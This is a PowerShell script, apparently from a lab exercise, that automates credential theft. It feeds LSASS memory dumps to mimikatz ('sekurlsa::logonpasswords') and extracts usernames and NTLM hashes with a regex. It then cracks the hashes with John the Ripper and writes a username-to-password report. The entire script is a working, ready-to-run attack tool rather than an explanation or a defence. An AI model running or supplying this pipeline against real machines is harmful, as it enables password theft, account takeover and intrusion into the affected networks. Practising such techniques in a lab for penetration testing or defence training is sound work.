#==================================================================================
# CONFIGURATION
#==================================================================================
$InputDirectory  = "C:\Users\Noe_WeakPass\Desktop\LSASS_File"
$MimiPath = "C:\Users\Noe_WeakPass\Downloads\mimikatz_trunk\x64\mimikatz.exe"
$JohnPath = "C:\Users\Noe_WeakPass\Desktop\john-1.9.0-jumbo-1-win64\run\john.exe"
$HashOutputs     = "C:\Users\Noe_WeakPass\Desktop\Final_Extracted_Hashes.txt"
$CrackedReport = "C:\Users\Noe_WeakPass\Desktop\Cracked_Passwords.txt"

# ==================================================================================
# EXTRACTION
# ==================================================================================
Write-Host "[*] Starting REFIXED Extraction (Full Name Support)..." -ForegroundColor Cyan # Why no pink option >:(

$DumpFiles = Get-ChildItem -Path $InputDirectory -Filter "*.DMP"
$HashResults = New-Object System.Collections.Generic.HashSet[string]

foreach ($File in $DumpFiles) {
    Write-Host "[+] Processing: $($File.Name)" -ForegroundColor Yellow
    $LogPath = "$($File.FullName).txt"
    $MimiArgs = "log $LogPath", "sekurlsa::minidump $($File.FullName)", "sekurlsa::logonpasswords", "exit"
    
    & $MimiPath $MimiArgs | Out-Null

    if (Test-Path $LogPath) {
        $RawContent = Get-Content $LogPath -Raw
        
        # --- REGEX EXPLANATION ---
        # (?si)          -> Single-line mode (dot matches newline), case-insensitive
        # Username\s*:\s*(?<user>.*?)[\r\n] -> Captures EVERYTHING after the colon until a New Line
        # .*?NTLM\s*:\s*(?<hash>[a-fA-F0-9]{32}) -> Skips to the next NTLM hash
        $Pattern = '(?si)Username\s*:\s*(?<user>.*?)[\r\n].*?NTLM\s*:\s*(?<hash>[a-fA-F0-9]{32})'
        $OurMatches = [regex]::Matches($RawContent, $Pattern)

        foreach ($Match in $OurMatches) {
            $U = $Match.Groups['user'].Value.Trim()
            $H = $Match.Groups['hash'].Value.Trim().ToLower()

            # Filter junk accounts
            if ($U -and $U -notlike "*$" -and $U -notmatch "\(null\)" -and $H -ne "31d6cfe0d16ae931b73c59d7e0c089c0") {
                if ($HashResults.Add("${U}:${H}")) {
                    Write-Host "    [FOUND] $U" -ForegroundColor Green
                }
            }
        }
        Remove-Item $LogPath -Force
    }
}

# ==================================================================================
# HASH OUTPUTS
# ==================================================================================
if ($HashResults.Count -gt 0) {
    $HashResults | Out-File -FilePath $HashOutputs -Encoding utf8
    Write-Host "`n[!] Success! $($HashResults.Count) unique identities saved." -ForegroundColor Cyan
} else {
    Write-Error "No hashes found. Check Admin privileges or DMP validity."
}

# ==================================================================================
# SHOW RESULTS
# ==================================================================================
Write-Host "[*] Generating Username-to-Password report..." -ForegroundColor Cyan

if (Test-Path $HashOutputs) {

    # Read the complete reference file.
    # Format expected: Username:NTLMHash
    $OriginalIdentities = Get-Content $HashOutputs

    # Create a temporary John input file where the hash is used as the "username".
    # Format: NTLMHash:NTLMHash
    $JohnInputByHash = "C:\Users\Noe_WeakPass\Desktop\John_Input_By_Hash.txt"

    $HashOnlyLines = foreach ($Identity in $OriginalIdentities) {
        if ($Identity -match "^(?<user>.*?):(?<hash>[a-fA-F0-9]{32})$") {
            $hash = $Matches['hash'].Trim().ToLower()
            "$hash`:$hash"
        }
    }

    $HashOnlyLines |
        Select-Object -Unique |
        Out-File -FilePath $JohnInputByHash -Encoding ascii

    # Run John using the hash-based input file.
    & $JohnPath --format=NT "$JohnInputByHash" | Out-Null

    # Format: NTLMHash:Password
    $JohnShow = & $JohnPath --show --format=NT "$JohnInputByHash"

    # Build lookup table:
    # Key   = NTLM hash
    # Value = cracked password
    $HashToPasswordTable = @{}

    foreach ($Line in $JohnShow) {
        if ($Line -match "^(?<hash>[a-fA-F0-9]{32}):(?<pass>.+)$") {
            $hash = $Matches['hash'].Trim().ToLower()
            $pass = $Matches['pass'].Trim()

            if ($hash -and $pass) {
                $HashToPasswordTable[$hash] = $pass
            }
        }
    }

    # Build the final report from Final_Extracted_Hashes.txt.
    $FinalSummary = foreach ($Identity in $OriginalIdentities) {
        if ($Identity -match "^(?<user>.*?):(?<hash>[a-fA-F0-9]{32})$") {
            $user = $Matches['user'].Trim()
            $hash = $Matches['hash'].Trim().ToLower()

            if ($HashToPasswordTable.ContainsKey($hash)) {
                "$user : $hash : $($HashToPasswordTable[$hash])"
            } else {
                "$user : $hash : N/A"
            }
        }
    }

    $FinalSummary |
        Out-File -FilePath $CrackedReport -Encoding utf8

    Write-Host "[!] Report Created: $CrackedReport" -ForegroundColor Green
    notepad $CrackedReport

} else {
    Write-Error "Identity file not found: $HashOutputs"
}